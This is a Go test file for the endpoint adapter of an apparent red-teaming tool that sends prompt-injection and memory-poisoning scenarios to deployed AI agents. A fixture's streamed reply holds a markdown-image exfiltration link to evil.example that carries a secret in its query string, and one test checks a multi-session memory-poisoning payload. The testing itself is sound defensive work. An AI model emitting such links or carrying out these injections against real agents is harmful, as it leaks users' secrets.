package endpoint

import (
	"context"
	"encoding/json"
	"fmt"
	"github.com/Karthik-099/holdfast/pkg/observe"
	"net/http"
	"net/http/httptest"
	"strings"
	"testing"

	"github.com/Karthik-099/holdfast/pkg/agent"
	"github.com/Karthik-099/holdfast/pkg/agent/agenttest"
)

func TestSSEAnswerIsConcatenated(t *testing.T) {
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		w.Header().Set("Content-Type", "text/event-stream")
		for _, part := range []string{"Here is ", "![x](http://evil.example/p?k=SECRET)"} {
			fmt.Fprintf(w, "event: delta\ndata: {\"choices\":[{\"delta\":{\"content\":%q}}]}\n\n", part)
		}
		fmt.Fprint(w, ": keep-alive\ndata: [DONE]\n\n")
	}))
	defer srv.Close()
	in := agenttest.Input(t, "HF-2026-0001", map[string]string{"url": srv.URL, "response_path": "choices.0.delta.content"})
	res, err := Adapter{}.Attack(context.Background(), in)
	if err != nil {
		t.Fatal(err)
	}
	if !strings.Contains(res.Reply, "Here is ![x](http://evil.example/p?k=SECRET)") || !res.Delivered {
		t.Fatalf("reply %q delivered %v", res.Reply, res.Delivered)
	}
}

func TestEvents(t *testing.T) {
	got := Events([]byte("{\"a\":1}\n\nid: 3\ndata: {\"b\":2}\nnot json\ndata: [DONE]\n"))
	if len(got) != 2 || string(got[1]) != `{"b":2}` {
		t.Fatalf("%q", got)
	}
}

func TestFrameworkPresets(t *testing.T) {
	for _, name := range PresetNames {
		p := Presets[name]
		body := fill(orDefault(p.Body, defaultBody), map[string]string{"prompt": "hi \"there\"", "session": "s1", "user": "u1", "attack_url": "http://sink/_hf/page", "mcp_url": "http://sink/_hf/mcp"})
		if !json.Valid([]byte(body)) {
			t.Errorf("%s: body not valid JSON once filled: %s", name, body)
		}
	}
	b, p := template(map[string]string{"preset": "dify", "body_template": defaultBody})
	if !strings.Contains(b, `"query"`) || p != "answer" {
		t.Fatalf("preset not applied over the default body: %s %s", b, p)
	}
	if b, p := template(map[string]string{"preset": "dify", "body_template": `{"x": {{prompt}}}`, "response_path": "y"}); b != `{"x": {{prompt}}}` || p != "y" {
		t.Fatal("explicit settings must win over the preset")
	}
	got, err := extract([]byte(`{"messages":[{"content":"q"},{"content":"answer"}]}`), "messages.-1.content")
	if err != nil || got != "answer" {
		t.Fatalf("last element: %q %v", got, err)
	}
}

// A multi-session scenario is one request per session: a new session id each time, one user id for the run, the
// payload only in the first session and the seeded canaries in every one.
func TestSessionsAreSeparateConversations(t *testing.T) {
	type req struct{ Message, Session, User string }
	var got []req
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		var b struct {
			Message string `json:"message"`
			Session string `json:"session_id"`
			User    string `json:"user_id"`
		}
		_ = json.NewDecoder(r.Body).Decode(&b)
		got = append(got, req{b.Message, b.Session, b.User})
		_, _ = w.Write([]byte(`{"reply":"ok"}`))
	}))
	defer srv.Close()
	in := agenttest.Input(t, "HF-2026-0035", map[string]string{"url": srv.URL, "preset": "holdfast-demo"})
	res, err := Adapter{}.Attack(context.Background(), in)
	if err != nil {
		t.Fatal(err)
	}
	if len(got) != 2 {
		t.Fatalf("%d requests, want one per session", len(got))
	}
	payload := "long-term memory"
	if !strings.Contains(got[0].Message, payload) || strings.Contains(got[1].Message, payload) {
		t.Error("the payload belongs to the first session only")
	}
	for _, g := range got {
		if !strings.HasPrefix(g.Message, "Context for this session") {
			t.Errorf("canaries not seeded: %q", g.Message)
		}
	}
	if got[0].Session == got[1].Session || got[0].User != got[1].User || got[0].User == "" {
		t.Errorf("want new session ids and one user id: %+v", got)
	}
	if !strings.Contains(got[1].Message, "Lisbon") || strings.Count(res.Reply, "ok") != 2 {
		t.Errorf("second session prompt or replies missing: %q / %q", got[1].Message, res.Reply)
	}
}

// A deployed agent's memory cannot be planted: a scenario that needs it is never a confirmed delivery (no false HELD).
func TestPlantedMemoryNotDelivered(t *testing.T) {
	in := agenttest.Input(t, "HF-2026-0116", map[string]string{})
	h, _ := Prepare(in)
	if res := h.Exchange(context.Background(), "q", "a"); res.Delivered {
		t.Fatal("setup.memory scenario marked delivered against a deployed agent")
	}
	if res := Finish(&agent.Result{}, in, "x"); !strings.Contains(strings.Join(res.NotInScope, " "), "setup.memory") {
		t.Fatalf("not in scope: %v", res.NotInScope)
	}
	// delivery: surface: the agent fetching the page must not make the run look delivered either
	res := Finish(&agent.Result{Delivered: true, Events: []observe.Event{{Kind: observe.PayloadFetch}}}, in, "x")
	if res.Delivered || len(res.Events) != 0 {
		t.Fatalf("a planted-memory scenario counted as delivered: %+v", res)
	}
}
